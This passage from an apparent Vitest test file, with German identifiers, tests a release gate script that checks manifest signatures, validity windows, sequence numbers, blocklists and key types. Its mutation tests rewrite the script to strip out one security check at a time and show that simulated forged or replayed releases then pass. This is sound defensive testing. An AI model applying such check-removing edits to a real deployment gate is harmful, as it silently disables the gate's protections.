    expect(letzter).toContain("ENV CENTRIC_TOR_RUECKWEG=1\n");
    expect(lauf("rueckweg").aus).toBe("TOR rueckweg ABGELEHNT schon-zurueck\n");
    expect(lauf("status").aus).toContain(`aktiv=${C1}`);
  });
  it("Ziel inzwischen gesperrt ⇒ kein Rückweg", () => {
    const [b1] = zweiAuslieferungen();
    schreibe(path.join(tor, "sperrliste"), `bild ${b1}\n`);
    const vorher = schalterAufrufe();
    expect(lauf("rueckweg").code).toBe(3);
    expect(schalterAufrufe()).toBe(vorher);
  });
});

/* Mutationsbelege: Prüfung einzeln entfernen ⇒ der zugehörige Angriff geht durch (Schalter läuft). */
describe.skipIf(!LINUX)("Mutationsbelege", () => {
  const MUTANTEN = [
    ["Signaturprüfung", "tor.sh", '|| ablehnen signatur', '|| :', () => signiere(manifest(), { name: "agent" })],
    ["Frist", "tor.sh", 'frist_gilt || ablehnen frist', ': || ablehnen frist', () => signiere(manifest({ aus: iso(-3 * 3600), bis: iso(-60) }))],
    ["Nummer", "tor.sh", '((M_NUMMER > n)) || ablehnen nummer', ': || ablehnen nummer',
      () => { schreibe(path.join(zustand, "letzte-nummer"), "5\n", 0o600); signiere(manifest({ nummer: 4 })); }],
    ["Commit-Sperre", "tor.sh", '! gesperrt commit "$M_COMMIT" ||', ': ||', () => { signiere(manifest()); schreibe(path.join(tor, "sperrliste"), `commit ${C1}\n`); }],
    ["Bild-Sperre", "tor.sh", '! gesperrt bild "$M_BILD" ||', ': ||', () => { signiere(manifest()); schreibe(path.join(tor, "sperrliste"), `bild ${bildVon(C1)}\n`); }],
    ["Sperrliste fail-closed", "tor.sh", 'sperrliste_laden || unsicher sperrliste', 'sperrliste_laden || :',
      () => { signiere(manifest()); schreibe(path.join(tor, "sperrliste"), `COMMIT ${C1}\ncommit ${C1}\n`); }],
    ["Abnahmepflicht", "tor.sh", '|| ablehnen abnahme', '|| :', () => {
      signiere(manifest());
      const f = path.join(zustand, "kandidaten", bildVon(C1).slice(7));
      schreibe(f, lies(f).replace("abgenommen", "gebaut"), 0o600);
    }],
    ["Bildabgleich", "tor.sh", 'bild_passt "$M_BILD" "$M_COMMIT" "$M_QUELLE" || ablehnen bild', ': || ablehnen bild', () => {
      signiere(manifest());
      schreibe(path.join(stub, "bilder", bildVon(C1).slice(7)), `${bildVon(C1)} ${C2} ${quelleSumme[C1]}\n`);
    }],
    ["kanonische Form", "tor.sh", '"$M_NUMMER" "$M_COMMIT" "$M_QUELLE" "$M_BILD" "$M_AUS" "$M_BIS" "$M_PAKETE" | cmp -s - "$f"',
      '"$M_NUMMER" "$M_COMMIT" "$M_QUELLE" "$M_BILD" "$M_AUS" "$M_BIS" "$M_PAKETE" >/dev/null', () => signiere(manifest().slice(0, -1))],
    ["Schlüsselart", "lib/pruefer-ssh.sh", '[[ "${BASH_REMATCH[1]}" == "$SCHLUESSELART" ]] || return 1', ':',
      () => { signiere(manifest()); konfig({ SCHLUESSELART: "sk-ssh-ed25519@openssh.com" }); }],
  ];
  it.each(MUTANTEN)("%s: Original wehrt ab, Mutant lässt durch", (_n, datei, alt, neu, angriff) => {
    abgenommen(C1);
    angriff();
    const vorher = lauf("ausliefern");
    expect(vorher.code).not.toBe(0);
    expect(schalterAufrufe()).toBe("");
    const f = path.join(tor, datei);
    const text = lies(f);
    expect(text.includes(alt)).toBe(true);
    schreibe(f, text.split(alt).join(neu), 0o755);
    const r = lauf("ausliefern");
    expect(r.aus).toContain("OK ausgeliefert");
    expect(schalterAufrufe()).toContain("ARGS ");
  });
  it("Verwendet-Prüfung: Mutant liefert denselben Commit zweimal aus", () => {
    abgenommen(C1);
    signiere(manifest({ nummer: 1 })); lauf("ausliefern");
    signiere(manifest({ nummer: 2 }));
    expect(lauf("ausliefern").code).toBe(3);
    const f = path.join(tor, "tor.sh");
    schreibe(f, lies(f).replace("|| ablehnen verwendet", "|| :"), 0o755);
    expect(lauf("ausliefern").aus).toContain("OK ausgeliefert");
    expect(schalterAufrufe().match(/^ARGS /gm)).toHaveLength(2);
  });
});
